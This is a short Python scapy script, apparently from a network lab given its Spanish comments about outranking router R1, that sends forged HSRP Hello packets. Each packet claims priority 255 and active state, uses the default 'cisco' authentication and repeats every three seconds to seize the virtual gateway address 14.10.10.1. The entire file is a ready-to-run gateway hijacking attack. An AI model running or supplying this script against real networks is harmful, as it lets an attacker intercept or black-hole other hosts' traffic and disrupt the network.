#!/usr/bin/env python3
from scapy.all import IP, UDP, Raw, send
import socket

IFACE = "eth0"
VIRTUAL_IP = "14.10.10.1"

payload = bytes([
    0x00,  # version
    0x00,  # op code (hello)
    0x10,  # state = active (16)
    0x03,  # hellotime
    0x0a,  # holdtime
    0xff,  # priority (255, gana a R1 con 110)
    0x01,  # group 1
    0x00,  # reserved
]) + b"cisco\x00\x00\x00" + socket.inet_aton(VIRTUAL_IP)

pkt = IP(src="14.10.10.50", dst="224.0.0.2") / UDP(sport=1985, dport=1985) / Raw(load=payload)

print(f"[+] Enviando HSRP Hello falso (priority=255) a {VIRTUAL_IP} por {IFACE}")
send(pkt, iface=IFACE, loop=1, inter=3, verbose=1)
